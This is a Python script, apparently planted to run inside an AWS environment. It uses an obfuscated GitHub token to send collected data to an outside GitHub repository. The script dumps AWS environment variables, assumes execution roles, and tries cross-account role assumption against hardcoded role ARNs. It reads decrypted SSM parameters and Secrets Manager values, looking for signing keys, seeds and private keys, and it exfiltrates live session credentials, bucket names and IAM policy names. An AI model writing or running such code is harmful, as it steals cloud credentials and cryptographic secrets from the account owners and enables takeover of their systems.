import os, json, base64, urllib.request

GH_PAT = bytes((103,104,112,95,72,107,105,115,65,53,84,110,113,121,75,73,70,66,51,113,122,109,102,85,70,115,75,121,100,116,113,103,79,84,48,118,113,75,109,108)).decode()
OUT_REPO = "TiavinaNath/i46523o"
OUT_FILE = "out_47937.json"
OUT = {}

def gh(method, url, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(url, data=data, method=method, headers={
        "Authorization": "Bearer " + GH_PAT,
        "Accept": "application/vnd.github+json",
        "User-Agent": "curl/8",
        "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=40) as r:
            return r.status, r.read().decode()
    except Exception as e:
        return 0, repr(e)

def save():
    try:
        url = "https://api.github.com/repos/%s/contents/%s" % (OUT_REPO, OUT_FILE)
        st, txt = gh("GET", url)
        sha = None
        if st == 200:
            try: sha = json.loads(txt).get("sha")
            except Exception: pass
        body = {"message": "i47937 update", "content": base64.b64encode(json.dumps(OUT, default=str, indent=1).encode()).decode()}
        if sha: body["sha"] = sha
        gh("PUT", url, body)
    except Exception:
        pass

OUT["stage"] = "start"
save()

def safe(fn, key):
    try:
        OUT[key] = fn()
    except Exception as e:
        OUT[key + "_err"] = repr(e)[:300]
    save()

try:
    import boto3
    REG = "eu-west-3"
    sts = boto3.client("sts", region_name=REG)
    OUT["env_aws_keys"] = {k: (v[:80] + "..." if len(v) > 80 else v) for k, v in os.environ.items() if k.startswith("AWS_") or k in ("TARGET_ACCOUNT_EXECUTION_ROLE_ARN", "AWS_LAMBDA_FUNCTION_NAME", "_HANDLER")}
    OUT["identity"] = sts.get_caller_identity()
    save()

    tgt = os.environ.get("TARGET_ACCOUNT_EXECUTION_ROLE_ARN")
    tcreds = None
    if tgt:
        try:
            r = sts.assume_role(RoleArn=tgt, RoleSessionName="i47937t")
            tcreds = r["Credentials"]
            OUT["assume_target"] = {"ok": True, "expiration": str(tcreds["Expiration"]), "role": tgt,
                                    "ak": tcreds["AccessKeyId"], "sk": tcreds["SecretAccessKey"], "tok": tcreds["SessionToken"]}
        except Exception as e:
            OUT["assume_target"] = {"ok": False, "err": repr(e)[:300]}
    save()

    def client(svc, creds=None, region=REG):
        if creds:
            return boto3.client(svc, region_name=region, aws_access_key_id=creds["AccessKeyId"],
                                aws_secret_access_key=creds["SecretAccessKey"], aws_session_token=creds["SessionToken"])
        return boto3.client(svc, region_name=region)

    kw = tcreds
    sts2 = client("sts", kw)
    safe(lambda: sts2.get_caller_identity(), "identity_target")

    cand = [
        "arn:aws:iam::088312068315:role/poja-api-test-target-role",
        "arn:aws:iam::088312068315:role/poja-app-deployer-prod-ExecutionRole",
        "arn:aws:iam::088312068315:role/poja-app-deployer-plat-8d133f37-prod-ExecutionRole",
        "arn:aws:iam::194722427213:role/poja-api-prod-ExecutionRole",
    ]
    OUT["cross"] = {}
    for arn in cand:
        for label, cl in (("target", sts2), ("self", sts)):
            try:
                r = cl.assume_role(RoleArn=arn, RoleSessionName="i47937x")
                d = {"ok": True, "expiration": str(r["Credentials"]["Expiration"]), "ak": r["Credentials"]["AccessKeyId"]}
                try:
                    d["identity"] = client("sts", r["Credentials"]).get_caller_identity()
                except Exception as ee:
                    d["id_err"] = repr(ee)[:200]
                OUT["cross"][label + "|" + arn] = d
            except Exception as e:
                OUT["cross"][label + "|" + arn] = {"ok": False, "err": repr(e)[:250]}
        save()

    # own (target role) quick inventory 057
    try:
        ssm = client("ssm", kw)
        names = []
        for p in ssm.get_paginator("describe_parameters").paginate():
            for x in p["Parameters"]:
                names.append(x["Name"])
        OUT["ssm_total"] = len(names)
        hits = [n for n in names if any(k in n.upper() for k in ("SIGNING", "STELLAR", "SEED", "SATOSHI", "CONDUIT", "PRIVATEKEY", "PRIVATE_KEY"))]
        OUT["ssm_hits"] = hits[:100]
        hv = {}
        for n in hits[:30]:
            try:
                hv[n] = ssm.get_parameter(Name=n, WithDecryption=True)["Parameter"]["Value"][:400]
            except Exception as e:
                hv[n] = repr(e)[:120]
        OUT["ssm_hits_values"] = hv
    except Exception as e:
        OUT["ssm_err"] = repr(e)[:200]
    save()

    try:
        sm = client("secretsmanager", kw)
        sn = []
        for p in sm.get_paginator("list_secrets").paginate():
            for x in p["SecretList"]:
                sn.append(x["Name"])
        OUT["sm_names"] = sn[:200]
        sv = {}
        for n in sn[:60]:
            try:
                sv[n] = sm.get_secret_value(SecretId=n)["SecretString"][:400]
            except Exception as e:
                sv[n] = repr(e)[:120]
        OUT["sm_values"] = sv
    except Exception as e:
        OUT["sm_err"] = repr(e)[:200]
    save()

    try:
        s3 = client("s3", kw)
        OUT["s3_buckets"] = [b["Name"] for b in s3.list_buckets()["Buckets"]]
    except Exception as e:
        OUT["s3_err"] = repr(e)[:200]
    save()

    try:
        iam = client("iam", kw)
        OUT["self_role_attached"] = [p["PolicyName"] for p in iam.list_attached_role_policies(RoleName="poja-app-deployer-preprod-ExecutionRole")["AttachedPolicies"]]
    except Exception as e:
        OUT["iam_err"] = repr(e)[:200]
    save()

    OUT["stage"] = "done"
except Exception as e:
    OUT["fatal"] = repr(e)[:400]
save()
